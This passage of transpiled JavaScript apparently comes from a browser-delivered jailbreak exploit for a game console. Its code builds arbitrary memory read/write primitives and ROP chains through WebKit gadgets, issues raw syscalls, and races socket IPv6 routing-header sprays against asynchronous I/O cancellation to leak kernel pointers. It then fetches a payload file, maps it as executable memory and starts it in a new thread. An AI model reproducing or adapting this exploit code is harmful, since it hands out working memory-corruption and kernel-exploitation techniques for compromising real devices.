              _context0.p = 1;
              _leakCurthread = function _leakCurthread3() {
                _leakCurthread = _asyncToGenerator(_regenerator().m(function _callee9(w) {
                  var _i60, _o11, pr0, a, wu, _i61, samples, hitLo, hitHi, hits, pr, _i62, hi1, _lo4, hi2, drop, cutAt, cutTries, m, at, uniq, _i63, _samples, _v4, keys, _t12;
                  return _regenerator().w(function (_context9) {
                    while (1) switch (_context9.p = _context9.n) {
                      case 0:
                        toDv.setUint32(0, TOWAIT, true);
                        toDv.setUint32(4, 0, true);
                        new Uint8Array(lkNodes).fill(0);
                        for (_i60 = 0; _i60 < N_LEAK; _i60++) {
                          _o11 = _i60 * NODE_SZ;
                          put(lkNdv, _o11 + 0, LX);
                          put(lkNdv, _o11 + 8, LC);
                          put(lkNdv, _o11 + 16, M_AD);
                          put(lkNdv, _o11 + 48, _i60 === N_LEAK - 1 ? 0 : lkNad.add32(_o11 + NODE_SZ));
                        }
                        lkDv.setInt32(0, 1073741824, true);
                        lkDv.setInt32(16, 1073741824, true);
                        mU32[6] = 4;
                        mU32[7] = 0;
                        setNode0(lkNad, LC);
                        if (!N0DEC) {
                          _context9.n = 1;
                          break;
                        }
                        pr0 = presetNode0Dec();
                        mark("PR-N0DEC", "rv=" + pr0 + " at=0x" + NODE0_DEC.toString(16));
                        if (!(pr0 !== 0)) {
                          _context9.n = 1;
                          break;
                        }
                        return _context9.a(2, null);
                      case 1:
                        a = armOnce();
                        if (!(a.indexOf("ok") !== 0)) {
                          _context9.n = 2;
                          break;
                        }
                        mark("PR-LEAK-ARM", w.name + " " + a);
                        return _context9.a(2, null);
                      case 2:
                        wu = 0;
                        for (_i61 = 0; _i61 < 2e5; _i61++) {
                          mU8[128 + (_i61 & 15)] = _i61 & 255;
                          wu ^= mU32[OWNER_LO];
                        }
                        if (wu === 2147483647) mark("PR-WARM", "" + wu);
                        samples = [];
                        hitLo = 0, hitHi = 0, hits = 0;
                        pr = null;
                        try {
                          pr = w.fire(SYS.aio_multi_cancel, [idAd2, 1, stAd2]);
                        } catch (e) {}
                        _i62 = 0;
                      case 3:
                        if (!(_i62 < SPIN)) {
                          _context9.n = 5;
                          break;
                        }
                        mU8[128 + (_i62 & 15)] = _i62 & 255;
                        hi1 = mU32[OWNER_HI];
                        if (!(hi1 !== 0)) {
                          _context9.n = 4;
                          break;
                        }
                        _lo4 = mU32[OWNER_LO];
                        hi2 = mU32[OWNER_HI];
                        if (!(hi1 === hi2 && _lo4 !== 4)) {
                          _context9.n = 4;
                          break;
                        }
                        if (!hits) {
                          hitLo = _lo4;
                          hitHi = hi1;
                        }
                        hits++;
                        if (samples.length < 32) samples.push((hi1 >>> 0).toString(16).padStart(8, "0") + (_lo4 >>> 0).toString(16).padStart(8, "0"));
                        if (!(hits > 48)) {
                          _context9.n = 4;
                          break;
                        }
                        return _context9.a(3, 5);
                      case 4:
                        _i62++;
                        _context9.n = 3;
                        break;
                      case 5:
                        drop = 1073741824 - lkDv.getInt32(0, true);
                        cutAt = -1, cutTries = 0;
                        if (!CUT) {
                          _context9.n = 9;
                          break;
                        }
                        m = CUT_MARGIN;
                      case 6:
                        if (!(m <= CUT_MARGIN << 3)) {
                          _context9.n = 9;
                          break;
                        }
                        at = 1073741824 - lkDv.getInt32(0, true) + m;
                        if (!(at >= N_LEAK - 1)) {
                          _context9.n = 7;
                          break;
                        }
                        return _context9.a(3, 9);
                      case 7:
                        cutTries++;
                        lkF64[at * STRIDE_F64 + NEXT_F64] = 0;
                        if (!(1073741824 - lkDv.getInt32(0, true) < at)) {
                          _context9.n = 8;
                          break;
                        }
                        cutAt = at;
                        return _context9.a(3, 9);
                      case 8:
                        m <<= 1;
                        _context9.n = 6;
                        break;
                      case 9:
                        uniq = {};
                        for (_i63 = 0, _samples = samples; _i63 < _samples.length; _i63++) {
                          _v4 = _samples[_i63];
                          uniq[_v4] = (uniq[_v4] || 0) + 1;
                        }
                        keys = Object.keys(uniq);
                        mark("PR-LEAK", w.name + " hits=" + hits + " walked=" + drop + "/" + N_LEAK + " samples=" + (keys.length ? keys.map(function (k) {
                          return k + " x" + uniq[k];
                        }).join(" ") : "none"));
                        _context9.p = 10;
                        if (!pr) {
                          _context9.n = 11;
                          break;
                        }
                        _context9.n = 11;
                        return pr;
                      case 11:
                        _context9.n = 13;
                        break;
                      case 12:
                        _context9.p = 12;
                        _t12 = _context9.v;
                      case 13:
                        mark("PR-WALK-DONE", w.name + " walked=" + (1073741824 - lkDv.getInt32(0, true)) + "/" + N_LEAK + " broke_at=" + drop + " cut=" + cutAt + " tries=" + cutTries);
                        if (!(!hits || hitHi >>> 0 < 4294901760 || keys.length !== 1)) {
                          _context9.n = 14;
                          break;
                        }
                        return _context9.a(2, null);
                      case 14:
                        return _context9.a(2, new int64(hitLo >>> 0, hitHi >>> 0));
                    }
                  }, _callee9, null, [[10, 12]]);
                }));
                return _leakCurthread.apply(this, arguments);
              };
              leakCurthread = function _leakCurthread2(_x28) {
                return _leakCurthread.apply(this, arguments);
              };
              _pinWorker = function _pinWorker3() {
                _pinWorker = _asyncToGenerator(_regenerator().m(function _callee8(w, c) {
                  var rv, back;
                  return _regenerator().w(function (_context8) {
                    while (1) switch (_context8.n) {
                      case 0:
                        new Uint8Array(msk2Ab).fill(0);
                        msk2Dv.setUint32(0, 1 << c >>> 0, true);
                        _context8.n = 1;
                        return w.fire(SYS.cpuset_setaffinity, aw);
                      case 1:
                        rv = w.ctx.frameDv.getUint32(0, true) | 0;
                        new Uint8Array(msk2Ab).fill(0);
                        _context8.n = 2;
                        return w.fire(SYS.cpuset_getaffinity, aw);
                      case 2:
                        back = msk2Dv.getUint32(0, true) >>> 0;
                        return _context8.a(2, {
                          rv: rv,
                          back: back,
                          ok: rv === 0 && back === 1 << c >>> 0
                        });
                    }
                  }, _callee8);
                }));
                return _pinWorker.apply(this, arguments);
              };
              pinWorker = function _pinWorker2(_x26, _x27) {
                return _pinWorker.apply(this, arguments);
              };
              _bringWorker = function _bringWorker3() {
                _bringWorker = _asyncToGenerator(_regenerator().m(function _callee7(name) {
                  var w, sLo, sHi, arr, D, storage, mc, bf, wm, wv, wl, _k28, _val, inl, len, _t11;
                  return _regenerator().w(function (_context7) {
                    while (1) switch (_context7.n) {
                      case 0:
                        w = {
                          name: name,
                          armed: false,
                          wired: false
                        };
                        w.worker = new Worker("rpc_worker.js");
                        w.rpc = makeRpc(w.worker, name);
                        _context7.n = 1;
                        return w.rpc("ping", 15e3);
                      case 1:
                        _t11 = _context7.v;
                        if (!(_t11 !== "pong")) {
                          _context7.n = 2;
                          break;
                        }
                        throw new Error(name + " ping");
                      case 2:
                        sLo = 269484032, sHi = 3235774464;
                        _context7.n = 3;
                        return w.rpc("init", 15e3, sLo, sHi);
                      case 3:
                        arr = _context7.v;
                        keepAlive2.push(arr);
                        D = bufAddr(arr.buffer);
                        if (!(p.read4(D) >>> 0 !== sLo)) {
                          _context7.n = 4;
                          break;
                        }
                        throw new Error(name + " transfer");
                      case 4:
                        storage = p.read8(D.add32(16));
                        mc = ptrish(storage) ? p.read8(storage.add32(8)) : null;
                        if (!(!mc || !ptrish(mc))) {
                          _context7.n = 5;
                          break;
                        }
                        throw new Error(name + " walk");
                      case 5:
                        bf = p.read8(mc.add32(8));
                        wm = null, wv = null, wl = null;
                        _k28 = 1;
                      case 6:
                        if (!(_k28 <= 8)) {
                          _context7.n = 9;
                          break;
                        }
                        _val = p.read8(bf.sub32(8 * _k28));
                        if (ptrish(_val)) {
                          _context7.n = 7;
                          break;
                        }
                        return _context7.a(3, 8);
                      case 7:
                        inl = p.read8(_val.add32(16));
                        len = p.read4(_val.add32(24)) >>> 0;
                        if (inl.hi === 0 && inl.low === 2) {
                          if (!wl) wl = _val;
                        } else if (inl.hi > 0 && len === 6) {
                          if (!wm) wm = _val;
                        } else if (inl.hi > 0 && len === 48) {
                          if (!wv) wv = _val;
                        }
                      case 8:
                        ++_k28;
                        _context7.n = 6;
                        break;
                      case 9:
                        if (wm && wv && wl) {
                          _context7.n = 10;
                          break;
                        }
                        throw new Error(name + " shapes");
                      case 10:
                        w.master = wm;
                        w.origVector = p.read8(wm.add32(16));
                        p.write8(wm.add32(16), wv);
                        w.wired = true;
                        _context7.n = 11;
                        return w.rpc("setup", 15e3, wl.low, wl.hi);
                      case 11:
                        _context7.n = 12;
                        return w.rpc("armPivot", 15e3, G.G0.low, G.G0.hi);
                      case 12:
                        w.armed = true;
                        w.ctx = makeCtx();
                        w.fire = function (num3, args, ms) {
                          layout(w.ctx, stubAddr.get(num3), args);
                          return w.rpc("fire", ms === void 0 ? 2e4 : ms, w.ctx.S.low, w.ctx.S.hi);
                        };
                        return _context7.a(2, w);
                    }
                  }, _callee7);
                }));
                return _bringWorker.apply(this, arguments);
              };
              bringWorker = function _bringWorker2(_x25) {
                return _bringWorker.apply(this, arguments);
              };
              _relaunchPayload = function _relaunchPayload3() {
                _relaunchPayload = _asyncToGenerator(_regenerator().m(function _callee6() {
                  var blob, _r3, sz, m, entry, _o1, _lo3, _hi3, _k26, _k27, bad2, _o10, fn, expect, thr, rc, tdv, handle, _t0, _t1, _t10;
                  return _regenerator().w(function (_context6) {
                    while (1) switch (_context6.p = _context6.n) {
                      case 0:
                        blob = null;
                        _context6.p = 1;
                        _context6.n = 2;
                        return fetch(PAYLOAD_FILE);
                      case 2:
                        _r3 = _context6.v;
                        if (!_r3.ok) {
                          _context6.n = 4;
                          break;
                        }
                        _t0 = Uint8Array;
                        _context6.n = 3;
                        return _r3.arrayBuffer();
                      case 3:
                        _t1 = _context6.v;
                        blob = new _t0(_t1);
                      case 4:
                        _context6.n = 6;
                        break;
                      case 5:
                        _context6.p = 5;
                        _t10 = _context6.v;
                      case 6:
                        if (!(!blob || blob[0] !== 233)) {
                          _context6.n = 7;
                          break;
                        }
                        mark("JB-RELAUNCH", "file=" + PAYLOAD_FILE + " blob=unusable");
                        return _context6.a(2);
                      case 7:
                        sz = blob.length + 16383 & ~16383;
                        m = sc2(SYS.mmap, 0, sz, 7, 4098, -1, 0);
                        entry = new int64(m.lo, m.hi);
                        if (!(m.i32 === -1 || entry.hi >>> 0 === 0)) {
                          _context6.n = 8;
                          break;
                        }
                        mark("JB-RELAUNCH", "mmap failed err=" + errno());
                        return _context6.a(2);
                      case 8:
                        for (_o1 = 0; _o1 < blob.length; _o1 += 8) {
                          _lo3 = 0, _hi3 = 0;
                          for (_k26 = 0; _k26 < 4; _k26++) _lo3 |= (blob[_o1 + _k26] || 0) << 8 * _k26;
                          for (_k27 = 0; _k27 < 4; _k27++) _hi3 |= (blob[_o1 + 4 + _k27] || 0) << 8 * _k27;
                          p.write8(entry.add32(_o1), new int64(_lo3 >>> 0, _hi3 >>> 0));
                        }
                        bad2 = -1;
                        for (_o10 = 0; _o10 < blob.length && bad2 < 0; _o10++) if (p.read1(entry.add32(_o10)) !== blob[_o10]) bad2 = _o10;
                        if (!(bad2 >= 0)) {
                          _context6.n = 9;
                          break;
                        }
                        mark("JB-RELAUNCH", "copy MISMATCH@0x" + bad2.toString(16));
                        return _context6.a(2);
                      case 9:
                        fn = p.read8(webkitBase.add32(off.wk___imp_pthread_create));
                        expect = libkernelBase.add32(off.k_pthread_create);
                        if (!(fn.low !== expect.low || fn.hi !== expect.hi)) {
                          _context6.n = 10;
                          break;
                        }
                        mark("JB-RELAUNCH", "pthread_create got=" + fn + " want=" + expect);
                        return _context6.a(2);
                      case 10:
                        thr = new ArrayBuffer(8);
                        keepAlive2.push(thr);
                        new Uint8Array(thr).fill(0);
                        rc = callAddr(expect, [bufAddr(thr), 0, entry, 0]).i32;
                        tdv = new DataView(thr);
                        handle = new int64(tdv.getUint32(0, true), tdv.getUint32(4, true));
                        payloadRunning = rc === 0 && handle.hi >>> 0 > 0;
                        check("JB-RELAUNCH", payloadRunning, "file=" + PAYLOAD_FILE + " bytes=" + blob.length + " pthread_create=" + rc + " handle=" + handle);
                      case 11:
                        return _context6.a(2);
                    }
                  }, _callee6, null, [[1, 5]]);
                }));
                return _relaunchPayload.apply(this, arguments);
              };
              relaunchPayload = function _relaunchPayload2() {
                return _relaunchPayload.apply(this, arguments);
              };
              _adviseRestart = function _adviseRestart3() {
                _adviseRestart = _asyncToGenerator(_regenerator().m(function _callee5(why) {
                  var rb, rv, _t9;
                  return _regenerator().w(function (_context5) {
                    while (1) switch (_context5.p = _context5.n) {
                      case 0:
                        if (!restartAdvised) {
                          _context5.n = 1;
                          break;
                        }
                        return _context5.a(2);
                      case 1:
                        restartAdvised = true;
                        mark("RESTART-NEEDED", why + " -- FULL power off the console (not Rest Mode), then power on");
                        bigRed("RESTART REQUIRED\n\n" + why + "\n\nFULL power off (not Rest Mode), then power on");
                        _context5.p = 2;
                        if (!(!p || !callAddr || !libkernelBase)) {
                          _context5.n = 3;
                          break;
                        }
                        mark("RESTART-MANUAL", "no memory primitive - reboot by hand");
                        return _context5.a(2);
                      case 3:
                        rb = dynsymLookup("reboot");
                        if (rb) {
                          _context5.n = 4;
                          break;
                        }
                        mark("RESTART-MANUAL", "reboot not exported by libkernel - reboot by hand");
                        return _context5.a(2);
                      case 4:
                        mark("RESTART-AUTO", "trying reboot() via " + rb);
                        rv = callAddr(rb, [0, 0]).i32;
                        mark("RESTART-AUTO", "reboot() returned " + rv + " (sandbox blocked it) - reboot by hand");
                        _context5.n = 6;
                        break;
                      case 5:
                        _context5.p = 5;
                        _t9 = _context5.v;
                        mark("RESTART-MANUAL", "auto-reboot failed: " + (_t9 && _t9.message) + " - reboot by hand");
                      case 6:
                        return _context5.a(2);
                    }
                  }, _callee5, null, [[2, 5]]);
                }));
                return _adviseRestart.apply(this, arguments);
              };
              adviseRestart = function _adviseRestart2(_x20) {
                return _adviseRestart.apply(this, arguments);
              };
              bufAddr = function bufAddr(ab) {
                var c = p.leakval(ab);
                return p.read8(p.read8(c.add32(off.wk_ArrayBuffer_m_impl)).add32(off.wk_ArrayBuffer_m_contents_m_data));
              }, put = function put(dv, at, v2) {
                if (typeof v2 === "number") {
                  dv.setUint32(at, v2 >>> 0, true);
                  dv.setUint32(at + 4, v2 < 0 ? 4294967295 : 0, true);
                } else {
                  dv.setUint32(at, v2.low >>> 0, true);
                  dv.setUint32(at + 4, v2.hi >>> 0, true);
                }
              }, makeCtx = function makeCtx() {
                var sb = new ArrayBuffer(32),
                  pb = new ArrayBuffer(PB_SIZE);
                var kb = new ArrayBuffer(8192),
                  fb = new ArrayBuffer(64);
                keepAlive2.push(sb, pb, kb, fb);
                var c = {
                  storeDv: new DataView(sb),
                  pivotDv: new DataView(pb),
                  stackDv: new DataView(kb),
                  frameDv: new DataView(fb),
                  stackU8: new Uint8Array(kb),
                  frameU8: new Uint8Array(fb)
                };
                keepAlive2.push(c.storeDv, c.pivotDv, c.stackDv, c.frameDv, c.stackU8, c.frameU8);
                c.S = bufAddr(sb);
                c.P = bufAddr(pb);
                c.K = bufAddr(kb);
                c.F = bufAddr(fb);
                put(c.storeDv, 0, G.G1);
                put(c.storeDv, 8, c.P);
                put(c.storeDv, 16, G.G3);
                put(c.storeDv, 24, G.G2);
                put(c.pivotDv, 0, c.P);
                put(c.pivotDv, 16, G.G5);
                put(c.pivotDv, 32, G.G4);
                return c;
              }, layout = function layout(c, target, args) {
                c.stackU8.fill(0);
                c.frameU8.fill(0);
                var insts = [];
                for (var i = 0; i < args.length; ++i) {
                  insts.push(argGadget[i]);
                  insts.push(args[i]);
                }
                var targetIdx = insts.length;
                insts.push(target);
                insts.push(G.POP_RDI_RET);
                insts.push(c.F);
                insts.push(G.MOV_RDI_RAX_RET);
                insts.push(G.POP_RAX_RET);
                insts.push(JSVALUE_UNDEFINED);
                insts.push(G.LEAVE_RET);
                var at = 8192 - 8 * insts.length;
                if ((c.K.low + at + 8 * targetIdx & 15) !== 0) at -= 8;
                for (var _i41 = 0; _i41 < insts.length; ++_i41) put(c.stackDv, at + 8 * _i41, insts[_i41]);
                put(c.pivotDv, off.pivot_view_sp, c.K.add32(at));
              }, callAddr = function callAddr(target, args) {
                layout(M, target, args);
                var saved = p.read8(pivotCell);
                p.write8(pivotCell, M.S);
                Math.expm1(pivotObj);
                p.write8(pivotCell, saved);
                return {
                  lo: M.frameDv.getUint32(0, true),
                  hi: M.frameDv.getUint32(4, true),
                  i32: M.frameDv.getUint32(0, true) | 0
                };
              }, errno = function errno() {
                var r = callAddr(errorFn, []);
                var a = new int64(r.lo, r.hi);
                return a.hi === 0 && a.low === 0 ? -1 : p.read4(a) | 0;
              }, dynsymLookup = function dynsymLookup(name) {
                var B2 = libkernelBase;
                var rd42 = function rd42(a) {
                  return p.read4(a) >>> 0;
                };
                var rd82 = function rd82(a) {
                  return p.read8(a);
                };
                if (!globalThis.__elf) {
                  var phoff = rd82(B2.add32(32));
                  var phentsize = rd42(B2.add32(54)) & 65535;
                  var phnum = rd42(B2.add32(56)) & 65535;
                  var dynV = null;
                  for (var k = 0; k < phnum; k++) {
                    var ph = B2.add32(phoff).add32(k * phentsize);
                    if (rd42(ph) === 2) {
                      dynV = rd82(ph.add32(16));
                      break;
                    }
                  }
                  var strV = null,
                    symV = null,
                    hashV = null,
                    symEnt = 24;
                  for (var _k3 = 0; _k3 < 4096; _k3++) {
                    var tag = rd82(dynV.add32(_k3 * 16));
                    var val = rd82(dynV.add32(_k3 * 16 + 8));
                    if (tag.hi === 0 && tag.low === 0) break;
                    if (tag.low === 5) strV = val;else if (tag.low === 6) symV = val;else if (tag.low === 4) hashV = val;else if (tag.low === 11) symEnt = val.low >>> 0;
                  }
                  globalThis.__elf = {
                    strV: strV,
                    symV: symV,
                    hashV: hashV,
                    symEnt: symEnt
                  };
                }
                var E = globalThis.__elf;
                var h = 0;
                for (var i = 0; i < name.length; i++) h = (h << 4) + name.charCodeAt(i);
                var g2 = h & 4026531840;
                if (g2) h ^= g2 >>> 24;
                h &= ~g2;
                var B22 = libkernelBase;
                var nb = function nb(a) {
                  return p.read4(a) >>> 0;
                };
                var nbucket = nb(B22.add32(E.hashV));
                var idx = nb(B22.add32(E.hashV).add32(8 + h % nbucket * 4));
                var guard = 0;
                while (idx !== 0 && guard++ < 4096) {
                  var sym = B22.add32(E.symV).add32(idx * E.symEnt);
                  var nameOff = nb(sym);
                  var s = "";
                  for (var _i42 = 0; _i42 < 64; _i42++) {
                    var ch = p.read1(B22.add32(E.strV).add32(nameOff + _i42));
                    if (ch === 0) break;
                    s += String.fromCharCode(ch);
                  }
                  if (s === name) return B22.add32(p.read8(sym.add32(8)));
                  idx = nb(B22.add32(E.hashV).add32(8 + nbucket * 4 + idx * 4));
                }
                return null;
              }, bigRed = function bigRed(msg) {
                try {
                  var d = document.getElementById("bigred");
                  if (!d) {
                    d = document.createElement("div");
                    d.id = "bigred";
                    d.style.cssText = "position:fixed;left:0;top:0;width:100%;height:100%;background:#000;color:#ff2222;z-index:999999;font-size:26px;font-weight:bold;text-align:center;padding-top:38%;font-family:sans-serif;white-space:pre-wrap;line-height:1.4;";
                    document.body.appendChild(d);
                  }
                  d.textContent = msg;
                } catch (e) {}
              }, makeRpc = function makeRpc(wk, name) {
                var seq = 0;
                var pending = new Map();
                wk.onmessage = function (e) {
                  var d = e.data || {};
                  var slot = pending.get(d.id);
                  if (!slot) return;
                  pending.delete(d.id);
                  if (slot.timer) clearTimeout(slot.timer);
                  if (d.type === "err") slot.reject(new Error(String(d.value)));else slot.resolve(d.value);
                };
                wk.onerror = function (e) {
                  return mark("WORKER-ONERROR", name + " " + (e && e.message ? e.message : String(e)));
                };
                return function call(fname, timeoutMs) {
                  for (var _len = arguments.length, args = new Array(_len > 2 ? _len - 2 : 0), _key = 2; _key < _len; _key++) {
                    args[_key - 2] = arguments[_key];
                  }
                  return new Promise(function (resolve, reject) {
                    var id = seq++;
                    var timer = timeoutMs > 0 ? setTimeout(function () {
                      pending.delete(id);
                      reject(new Error(name + ": timeout waiting for " + fname));
                    }, timeoutMs) : null;
                    pending.set(id, {
                      resolve: resolve,
                      reject: reject,
                      timer: timer
                    });
                    wk.postMessage({
                      id: id,
                      name: fname,
                      args: args
                    });
                  });
                };
              }, ptrish = function ptrish(v2) {
                return v2.hi > 0 && v2.hi < 65536 && (v2.low & 7) === 0;
              }, setNode0 = function setNode0(nextAddr, secondDec) {
                new Uint8Array(pAb).fill(0);
                pDv.setUint8(1, RTH_LEN2);
                pDv.setUint8(3, RTH_SEGLEFT);
                put(pDv, 8, secondDec);
                put(pDv, 16, M_AD);
                put(pDv, 48, nextAddr);
              }, presetNode0Dec = function presetNode0Dec() {
                n0dDv.setUint32(0, 4, true);
                n0dDv.setUint32(4, 0, true);
                return sc2(SYS.getsockopt, POOL[0], SOL_SOCKET, SO_TYPE, NODE0_DEC, n0dAd).i32;
              }, armOnce = function armOnce() {
                try {
                  if (typeof A !== "undefined" && A) A.busy = 1;
                } catch (e) {}
                var g2 = armCount + 1;
                var at = function at(t, d) {
                  if (armTrace) trace(t, "a=" + g2 + " " + d);
                };
                at("ARM-P1-FREE", "pool=" + POOL.length);
                var _iterator9 = _createForOfIteratorHelper(POOL),
                  _step9;
                try {
                  for (_iterator9.s(); !(_step9 = _iterator9.n()).done;) {
                    var fd = _step9.value;
                    sc2(SYS.setsockopt, fd, IPPROTO_IPV62, IPV6_RTHDR2, 0, 0);
                  }
                } catch (err) {
                  _iterator9.e(err);
                } finally {
                  _iterator9.f();
                }
                at("ARM-P2-SUBMIT", "freed=" + POOL.length);
                var rs = sc2(SYS.aio_submit_cmd, 1 | 4096, bufAddr(rqAb), NUM2, 3, idAd2).i32;
                if (rs !== 0) {
                  at("ARM-SUBMIT-FAIL", "rs=" + rs);
                  return "submit=" + rs;
                }
                toDv.setUint32(0, TOWAIT, true);
                toDv.setUint32(4, 0, true);
                at("ARM-P3-WAIT", "to=" + TOWAIT + "us submit=0 to_rb=" + toDv.getUint32(0, true) + " toad=" + toAd);
                var tw0 = Date.now();
                sc2(SYS.aio_multi_wait, idAd2, NUM2, stAd2, 0, toAd);
                armedEver = true;
                waitMs = Date.now() - tw0;
                var n = 0;
                var _iterator0 = _createForOfIteratorHelper(POOL),
                  _step0;
                try {
                  for (_iterator0.s(); !(_step0 = _iterator0.n()).done;) {
                    var _fd8 = _step0.value;
                    if (sc2(SYS.setsockopt, _fd8, IPPROTO_IPV62, IPV6_RTHDR2, pAd, RTH_SIZE).i32 === 0) n++;
                  }
                } catch (err) {
                  _iterator0.e(err);
                } finally {
                  _iterator0.f();
                }
                armCount++;
                at("ARM-P5-ARMED", "sprayed=" + n + " wait=" + waitMs + "ms");
                return "ok sprayed=" + n + " wait=" + waitMs + "ms";
              }, wnode = function wnode(i, decAddr, sinkAddr, last) {
                var o = i * NODE_SZ;
                put(nodeDv, o + 0, decAddr);
                put(nodeDv, o + 8, sinkAddr);
                put(nodeDv, o + 16, M_AD);
                put(nodeDv, o + 24, 0);
                put(nodeDv, o + 32, 0);
                put(nodeDv, o + 40, 0);
                put(nodeDv, o + 48, last ? 0 : nodeAd.add32(o + NODE_SZ));
              }, neutralise = function neutralise(where, sink) {
                setNode0(0, sink);
                var renew2 = 0;
                var _iterator1 = _createForOfIteratorHelper(POOL),
                  _step1;
                try {
                  for (_iterator1.s(); !(_step1 = _iterator1.n()).done;) {
                    var fd = _step1.value;
                    if (sc2(SYS.setsockopt, fd, IPPROTO_IPV62, IPV6_RTHDR2, pAd, RTH_SIZE).i32 === 0) renew2++;
                  }
                } catch (err) {
                  _iterator1.e(err);
                } finally {
                  _iterator1.f();
                }
                mark("PR-NEUTRALISE-EARLY", where + " next=0 on " + renew2 + "/" + POOL.length);
              }, fireOk = function fireOk(where) {
                if (lastFire.n0 === 1 && lastFire.fsock >= 0) return true;
                mark("REFUSING-TO-INTERPRET", where + " node0_sink=" + lastFire.n0 + " f_socket=" + lastFire.fsock + " forced=" + (lastFire.faked ? 1 : 0));
                neutralise(where, N0SINK);
                return false;
              }, whoHasF = function whoHasF() {
                var found = -1,
                  hits = 0,
                  state0 = 0;
                for (var i = 0; i < POOL.length; i++) {
                  glDv.setInt32(0, RTH_SIZE, true);
                  glDv.setInt32(4, 0, true);
                  new Uint8Array(gfAb).fill(0);
                  if (sc2(SYS.getsockopt, POOL[i], IPPROTO_IPV62, IPV6_RTHDR2, gfAd, glAd).i32 !== 0) continue;
                  var st = gfDv.getUint32(32, true) >>> 0;
                  if (st !== 0) {
                    hits++;
                    if (found < 0) {
                      found = i;
                      state0 = st;
                    }
                  }
                }
                return {
                  idx: found,
                  hits: hits,
                  state: state0
                };
              }, reapNow = function reapNow(tag) {
                if (!REAP || reapedGen === armCount) return;
                wnode(0, DUM, DUM, true);
                reapedGen = armCount;
                var c = sc2(SYS.aio_multi_cancel, idAd2, NUM2, stAd2).i32;
                var stsC = "";
                for (var k = 0; k < NUM2; k++) stsC += (k ? "," : "") + (stDv2.getUint32(k * 4, true) >>> 0).toString(16);
                var p2 = sc2(SYS.aio_multi_poll, idAd2, NUM2, stAd2).i32;
                var stsP = "";
                for (var _k4 = 0; _k4 < NUM2; _k4++) stsP += (_k4 ? "," : "") + (stDv2.getUint32(_k4 * 4, true) >>> 0).toString(16);
                var d = sc2(SYS.aio_multi_delete, idAd2, NUM2, stAd2).i32;
                var sts = "";
                for (var _k5 = 0; _k5 < NUM2; _k5++) sts += (_k5 ? "," : "") + (stDv2.getUint32(_k5 * 4, true) >>> 0).toString(16);
                reapAt = Date.now();
                post("REAP", tag + " gen=" + reapedGen + " cancel=" + c + " poll=" + p2 + " delete=" + d + " c=[" + stsC + "] p=[" + stsP + "] st=[" + sts + "]");
              }, runChain = function runChain(nNodes, label) {
                snkDv.setInt32(0, 1073741824, true);
                snkDv.setInt32(32, 1073741824, true);
                trace("CH-MTX-PRE", label + " owner=" + (mU32[OWNER_HI] >>> 0).toString(16) + ":" + (mU32[OWNER_LO] >>> 0).toString(16) + " want=0:4");
                mU32[OWNER_LO] = 4;
                mU32[OWNER_HI] = 0;
                var a = "ok reused";
                if (fireIdx >= FIRES) {
                  var n0save = nodeAb.slice(0, NODE_SZ);
                  reapNow("pre-arm a=" + armCount);
                  new Uint8Array(nodeAb, 0, NODE_SZ).set(new Uint8Array(n0save));
                  setNode0(nodeAd, N0SINK);
                  a = armOnce();
                  if (a.indexOf("ok") !== 0) {
                    mark("PR-ARM-FAIL", label + " " + a);
                    return null;
                  }
                  fireIdx = 0;
                } else {
                  setNode0(nodeAd, N0SINK);
                }
                var fireN = fireIdx;
                sc2(SYS.aio_multi_cancel, idAd2.add32(4 * fireIdx), 1, stAd2);
                fireIdx++;
                trace("CH-CANCEL-DONE", label + " nodes=" + nNodes + " fire=" + fireN + "/" + FIRES + " arm=" + armCount + " returned");
                var moved = 1073741824 - snkDv.getInt32(0, true);
                var w = whoHasF();
                var faked = FAKEMISS >= 0 && armCount === FAKEMISS;
                var n0 = faked ? 0 : 1073741824 - snkDv.getInt32(32, true);
                lastFire = {
                  n0: n0,
                  fsock: w.idx,
                  fhits: w.hits,
                  faked: faked,
                  label: label
                };
                mark("PR-FIRE", label + " nodes=" + nNodes + " sink_moved=" + moved + " node0_sink=" + n0 + " forced=" + (faked ? 1 : 0) + " f_socket=" + w.idx + " f_hits=" + w.hits + " state=0x" + w.state.toString(16) + " (" + a + ")");
                if (n0 === 1 && w.idx < 0) mark("PR-F-UNSEEN", "node0 fired but no pool socket carries the state write -- F went to something outside the pool");
                return moved;
              }, simPattern = function simPattern(bv, low) {
                var w = bv << 24 >>> 0 | low & 16777215 | 0;
                var out = "";
                for (var k = 0; k < SWEEP; k++) {
                  w = w - STEPMAG | 0;
                  w = w - 1 | 0;
                  out += w <= 0 ? "1" : "0";
                }
                return out;
              }, decodeByte = function decodeByte(obs, low) {
                var hit = -1,
                  n = 0;
                for (var bv = 0; bv < 256; bv++) if (simPattern(bv, low) === obs) {
                  if (hit < 0) hit = bv;
                  n++;
                }
                return {
                  b: hit,
                  n: n
                };
              }, oracleAt = function oracleAt(addr, n, label) {
                var sAb = new ArrayBuffer(4);
                keepAlive2.push(sAb);
                var sDv = new DataView(sAb),
                  sAd = bufAddr(sAb);
                sDv.setInt32(0, 1073741824, true);
                var i = 0;
                for (var k = 0; k < n; k++) wnode(i++, addr, sAd, false);
                put(nodeDv, (i - 1) * NODE_SZ + 48, 0);
                if (runChain(i, label) === null) return null;
                if (!fireOk(label)) return null;
                var m = 1073741824 - sDv.getInt32(0, true);
                return {
                  m: m,
                  v: m > 0 ? n - m + 1 : 0
                };
              }, sweepAt = function sweepAt(stepAd, probeAd, low, label) {
                var sAb = new ArrayBuffer(4 * SWEEP);
                keepAlive2.push(sAb);
                var sDv = new DataView(sAb),
                  sAd = bufAddr(sAb);
                for (var k = 0; k < SWEEP; k++) sDv.setInt32(k * 4, 1073741824, true);
                var i = 0;
                for (var _k6 = 0; _k6 < SWEEP; _k6++) {
                  wnode(i++, stepAd, DUM, false);
                  wnode(i++, probeAd, sAd.add32(_k6 * 4), false);
                }
                put(nodeDv, (i - 1) * NODE_SZ + 48, 0);
                if (runChain(i, label) === null) return null;
                if (!fireOk(label)) return null;
                var obs = "";
                for (var _k7 = 0; _k7 < SWEEP; _k7++) obs += 1073741824 - sDv.getInt32(_k7 * 4, true) > 0 ? "1" : "0";
                return decodeByte(obs, low);
              }, planSub = function planSub(cur, delta) {
                var d = [delta & 255, delta >>> 8 & 255, delta >>> 16 & 255, delta >>> 24 & 255];
                var clean = true;
                for (var j = 1; j < 4; j++) if (d[j] > (cur >>> 8 * j & 255)) clean = false;
                return {
                  d: d,
                  n: d[0] + d[1] + d[2] + d[3],
                  clean: clean
                };
              }, emitSub = function emitSub(base, i, plan) {
                var pos = [];
